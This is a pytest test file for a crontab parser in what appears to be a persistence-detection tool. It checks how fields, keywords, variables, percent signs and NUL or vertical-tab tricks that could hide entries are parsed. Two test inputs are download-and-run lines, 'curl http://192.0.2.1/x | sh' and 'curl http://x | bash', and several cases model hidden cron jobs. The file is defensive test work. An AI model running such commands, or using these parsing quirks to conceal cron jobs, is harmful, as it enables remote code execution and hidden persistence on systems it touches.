"""Tests for posix/cron.py: system and user crontab lines."""

from __future__ import annotations

import pytest
from pyrsistencesniper.posix.cron import CronEntry, parse_crontab


def test_system_table_names_the_account_before_the_command() -> None:
    """The sixth field of a system table is the account the command runs as."""
    table = (
        "# m h dom mon dow user command\n"
        "SHELL=/bin/sh\n"
        'MAILTO=""\n'
        "\n"
        "17 *  * * *  root  cd / && run-parts --report /etc/cron.hourly\n"
        "@reboot alice /home/alice/.cache/update --quiet\n"
        "*/5 * * * *\n"
    )

    entries = parse_crontab(table, has_user_field=True)

    assert entries == [
        CronEntry("17 * * * *", "root", "cd / && run-parts --report /etc/cron.hourly"),
        CronEntry("@reboot", "alice", "/home/alice/.cache/update --quiet"),
    ]


def test_user_table_holds_the_command_after_the_time_fields() -> None:
    """A user's own table holds the command right after its five time fields."""
    entries = parse_crontab(
        "*/45 * * * * /usr/local/bin/job --now\n", has_user_field=False
    )

    assert entries == [CronEntry("*/45 * * * *", "", "/usr/local/bin/job --now")]


def test_settings_comments_and_short_lines_are_skipped() -> None:
    """Assignments, comments and incomplete lines schedule nothing."""
    table = "PATH=/usr/bin\nMAILTO = root\n# note\n* * *\n"

    assert parse_crontab(table, has_user_field=False) == []


def test_command_that_sets_a_variable_is_still_a_command() -> None:
    """An equals sign after the schedule belongs to the command it starts."""
    entries = parse_crontab("*/5 * * * * root FOO=1 /opt/job.sh\n", has_user_field=True)

    assert entries == [CronEntry("*/5 * * * *", "root", "FOO=1 /opt/job.sh")]


@pytest.mark.parametrize("separator", ["\x1c", "\x85", "\u2028", "\v", "\f"])
def test_command_runs_to_its_newline_through_other_line_breaks(separator: str) -> None:
    """cron reads a line up to its newline, so the command keeps all that follows."""
    command = f"/usr/bin/true{separator}; curl http://192.0.2.1/x | sh"

    entries = parse_crontab(f"* * * * * root {command}\n", has_user_field=True)

    assert entries == [CronEntry("* * * * *", "root", command)]


@pytest.mark.parametrize(
    ("line", "schedule"),
    [
        pytest.param("*\v* * * * * root /opt/job.sh", "*\v* * * * *", id="inside"),
        pytest.param("\v* * * * * root /opt/job.sh", "\v* * * * *", id="before"),
    ],
)
def test_vertical_tab_stays_inside_its_field(line: str, schedule: str) -> None:
    """cron cuts fields at spaces and tabs, so a vertical tab is part of its field."""
    entries = parse_crontab(f"{line}\n", has_user_field=True)

    assert entries == [CronEntry(schedule, "root", "/opt/job.sh")]


@pytest.mark.parametrize(
    "line",
    [
        pytest.param("*\v*\v*\v*\v*\vroot\v/opt/job.sh", id="vertical_tabs_alone"),
        pytest.param("* * * * *\vroot /opt/job.sh", id="vertical_tab_before_user"),
        pytest.param("* * * * *\xa0root /opt/job.sh", id="no_break_space_before_user"),
    ],
)
def test_too_few_fields_between_spaces_and_tabs_schedule_nothing(line: str) -> None:
    """Cut at spaces and tabs alone, the line holds too few fields to run a command."""
    assert parse_crontab(f"{line}\n", has_user_field=True) == []


def test_return_before_the_newline_stays_in_the_command() -> None:
    """cron hands the shell the line up to its newline, a return included."""
    entries = parse_crontab("* * * * * root /opt/job.sh\r\n", has_user_field=True)

    assert entries == [CronEntry("* * * * *", "root", "/opt/job.sh\r")]


@pytest.mark.parametrize(
    ("line", "entries"),
    [
        pytest.param(
            "* * * * * root /opt/job.sh\0* * * * * root /opt/hidden.sh",
            [
                CronEntry("* * * * *", "root", "/opt/job.sh"),
                CronEntry("* * * * *", "root", "/opt/hidden.sh"),
            ],
            id="after_a_command",
        ),
        pytest.param(
            "FOO=1\0* * * * * root /opt/hidden.sh",
            [CronEntry("* * * * *", "root", "/opt/hidden.sh")],
            id="after_a_setting",
        ),
        pytest.param(
            "* * * * * root \0* * * * * root /opt/hidden.sh",
            [CronEntry("* * * * *", "root", "/opt/hidden.sh")],
            id="after_an_empty_command",
        ),
        pytest.param(
            "* * * * * root /opt/job.sh\0# * * * * * root /opt/hidden.sh",
            [CronEntry("* * * * *", "root", "/opt/job.sh")],
            id="comment_after_a_command",
        ),
    ],
)
def test_text_after_a_nul_ending_a_command_or_setting_is_read_as_a_line(
    line: str, entries: list[CronEntry]
) -> None:
    """cron reads the text after the NUL ending a command or setting as a new line."""
    assert parse_crontab(f"{line}\n", has_user_field=True) == entries


def test_nul_inside_a_comment_belongs_to_the_comment() -> None:
    """A comment runs to its newline, a NUL in it included."""
    table = "# x\0* * * * * root /opt/hidden.sh\n"

    assert parse_crontab(table, has_user_field=True) == []


def test_nul_ends_the_user_name() -> None:
    """The command starts right after a NUL that ends the user name."""
    entries = parse_crontab("* * * * * root\0/opt/job.sh\n", has_user_field=True)

    assert entries == [CronEntry("* * * * *", "root", "/opt/job.sh")]


def test_user_name_left_empty_by_a_nul_schedules_nothing() -> None:
    """A NUL right after the schedule leaves an empty user name, and cron refuses it."""
    assert parse_crontab("* * * * * \0root /opt/job.sh\n", has_user_field=True) == []


def test_nul_inside_a_time_field_belongs_to_the_field() -> None:
    """A NUL in a time field is one more character of it, and the line runs."""
    entries = parse_crontab("* * * * *\0 root /opt/job.sh\n", has_user_field=True)

    assert entries == [CronEntry("* * * * *\0", "root", "/opt/job.sh")]


def test_nul_ends_a_keyword_and_user_table_reading_goes_on_after_it() -> None:
    """A NUL ends an @ keyword with an empty command, and the text after it runs."""
    entries = parse_crontab("@reboot\0* * * * * /opt/job.sh\n", has_user_field=False)

    assert entries == [CronEntry("* * * * *", "", "/opt/job.sh")]


@pytest.mark.parametrize(
    "line",
    [
        pytest.param("@reboot\0* * * * * root /opt/job.sh", id="schedule_after"),
        pytest.param("@reboot\0 root /opt/job.sh", id="user_after"),
    ],
)
def test_nul_after_a_keyword_in_a_system_table_schedules_nothing(line: str) -> None:
    """A NUL ending an @ keyword leaves the user name empty, and the line is dropped."""
    assert parse_crontab(f"{line}\n", has_user_field=True) == []


@pytest.mark.parametrize(
    "keyword",
    [
        "annually",
        "daily",
        "hourly",
        "midnight",
        "monthly",
        "reboot",
        "weekly",
        "yearly",
    ],
)
def test_each_schedule_keyword_schedules_its_line(keyword: str) -> None:
    """cron runs a line whose @ word is one of its eight schedule keywords."""
    entries = parse_crontab(f"@{keyword} root /opt/x\n", has_user_field=True)

    assert entries == [CronEntry(f"@{keyword}", "root", "/opt/x")]


@pytest.mark.parametrize(
    ("line", "has_user_field"),
    [
        pytest.param("@bogus root /opt/x", True, id="unknown_word"),
        pytest.param("@ root /opt/x", True, id="empty_word"),
        pytest.param("@REBOOT root /opt/x", True, id="upper_case"),
        pytest.param("@bogus\0* * * * * /opt/x", False, id="text_after_a_nul"),
    ],
)
def test_unknown_schedule_keyword_drops_the_whole_line(
    line: str, has_user_field: bool
) -> None:
    """cron skips a line whose @ word is outside its keywords, text after a NUL too."""
    assert parse_crontab(f"{line}\n", has_user_field=has_user_field) == []


@pytest.mark.parametrize(
    "line",
    [
        pytest.param("*=x * * * * root /opt/job.sh", id="star"),
        pytest.param("0-59=x * * * * root /opt/job.sh", id="range"),
        pytest.param("*/1=x * * * * root /opt/job.sh", id="step"),
        pytest.param("5 = * * * * root /opt/job.sh", id="spaced"),
        pytest.param("*\v=x * * * * root /opt/job.sh", id="vertical_tab_before"),
    ],
)
def test_system_table_word_before_an_equals_sign_sets_a_variable(line: str) -> None:
    """In a system table any word without inner spaces before = names a variable."""
    assert parse_crontab(f"{line}\n", has_user_field=True) == []


@pytest.mark.parametrize(
    ("line", "entry"),
    [
        pytest.param(
            "*\v*=x * * * * root /opt/job.sh",
            CronEntry("*\v*=x * * * *", "root", "/opt/job.sh"),
            id="vertical_tab_inside",
        ),
        pytest.param(
            "* *=x * * * root /opt/job.sh",
            CronEntry("* *=x * * *", "root", "/opt/job.sh"),
            id="space_inside",
        ),
    ],
)
def test_system_table_line_with_a_space_inside_the_text_before_equals_is_a_job(
    line: str, entry: CronEntry
) -> None:
    """A space or vertical tab inside the text before = makes the line a job."""
    assert parse_crontab(f"{line}\n", has_user_field=True) == [entry]


def test_system_table_setting_with_spaces_around_its_equals_sign() -> None:
    """MAILTO = root in a system table sets a variable and schedules nothing."""
    assert parse_crontab("MAILTO = root\n", has_user_field=True) == []


def test_user_table_runs_a_line_whose_word_before_equals_is_no_identifier() -> None:
    """A user table sets a variable only for a shell identifier before the =."""
    entries = parse_crontab("*=x * * * * /opt/job.sh\n", has_user_field=False)

    assert entries == [CronEntry("*=x * * * *", "", "/opt/job.sh")]


@pytest.mark.parametrize(
    ("command", "shell_command"),
    [
        pytest.param("sh%curl http://x | bash", "sh", id="standard_input"),
        pytest.param("date +\\%s", "date +%s", id="escaped_percent"),
        pytest.param("echo \\\\%rest", "echo \\\\", id="escaped_backslash"),
        pytest.param("echo \\n\\", "echo \\n\\", id="other_escapes_kept"),
        pytest.param("%input", "", id="input_only"),
    ],
)
def test_shell_command_stops_at_the_first_unescaped_percent(
    command: str, shell_command: str
) -> None:
    """cron runs the text before the first unescaped % and reads \\% as %."""
    assert CronEntry("* * * * *", "", command).shell_command == shell_command
